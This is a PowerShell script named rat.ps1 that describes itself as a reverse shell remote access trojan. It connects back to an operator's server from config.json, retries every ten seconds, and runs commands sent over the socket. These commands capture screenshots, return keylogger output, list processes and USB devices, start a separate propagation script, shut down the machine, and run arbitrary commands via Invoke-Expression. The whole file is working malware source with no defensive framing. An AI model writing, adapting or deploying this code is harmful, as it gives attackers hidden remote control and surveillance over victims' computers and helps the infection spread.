# rat.ps1 - Reverse shell RAT with command processing
# Connects back to operator PC and executes commands

$config = Get-Content "$PSScriptRoot\config.json" | ConvertFrom-Json
$server = $config.server
$port = $config.port
$hostId = $config.host_id

# Retry connection loop
function Connect-ToServer {
    while ($true) {
        try {
            $client = New-Object System.Net.Sockets.TCPClient($server, $port)
            $stream = $client.GetStream()
            $stream.ReadTimeout = 5000
            $writer = New-Object System.IO.StreamWriter($stream)
            $reader = New-Object System.IO.StreamReader($stream)

            # Send handshake with host ID
            $writer.WriteLine("CONNECT:$hostId")
            $writer.Flush()

            # Command loop
            while ($client.Connected) {
                $command = $reader.ReadLine()
                if ($null -eq $command) { break }
                if ($command -eq "exit") { break }

                $result = Execute-Command $command
                $writer.WriteLine($result)
                $writer.Flush()
            }

            $client.Close()
        } catch {
            Start-Sleep -Seconds 10
        }
    }
}

function Execute-Command($cmd) {
    switch -Wildcard ($cmd) {
        "get-screen" {
            Add-Type -AssemblyName System.Windows.Forms
            Add-Type -AssemblyName System.Drawing
            $screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
            $bmp = New-Object System.Drawing.Bitmap($screen.Width, $screen.Height)
            $gfx = [System.Drawing.Graphics]::FromImage($bmp)
            $gfx.CopyFromScreen($screen.Location, [System.Drawing.Point]::Empty, $screen.Size)
            $path = "$PSScriptRoot\logs\screenshot_$(Get-Date -Format 'yyyyMMdd_HHmmss').png"
            $bmp.Save($path)
            $gfx.Dispose()
            $bmp.Dispose()
            return "SCREENSHOT_SAVED:$path"
        }
        "get-keys" {
            $logFile = "$PSScriptRoot\logs\keys_$(Get-Date -Format 'yyyyMMdd').log"
            if (Test-Path $logFile) {
                $content = Get-Content $logFile -Tail 50 | Out-String
                return "KEYLOG:`n$content"
            }
            return "KEYLOG:empty"
        }
        "list-processes" {
            return (Get-Process | Select-Object -First 20 Name, Id, CPU | Format-Table | Out-String)
        }
        "list-usb" {
            return (Get-PnpDevice -Class USB | Format-Table | Out-String)
        }
        "propagate" {
            & "$PSScriptRoot\propagate.ps1"
            return "PROPAGATION_STARTED"
        }
        "info" {
            $info = @"
HOST:$hostId
USER:$env:USERNAME
COMPUTER:$env:COMPUTERNAME
UPTIME:$((Get-Date) - (Get-WmiObject Win32_OperatingSystem).ConvertToDateTime((Get-WmiObject Win32_OperatingSystem).LastBootUpTime))
"@
            return $info
        }
        "shutdown" {
            Shutdown /s /t 10
            return "SHUTTING_DOWN"
        }
        "restart" {
            Shutdown /r /t 10
            return "RESTARTING"
        }
        "kill-rat" {
            Stop-Process -Id $PID
            return "KILLED"
        }
        default {
            # Execute as PowerShell command
            try {
                $result = Invoke-Expression $cmd 2>&1 | Out-String
                return "OUTPUT:`n$result"
            } catch {
                return "ERROR:$($_.Exception.Message)"
            }
        }
    }
}

Connect-ToServer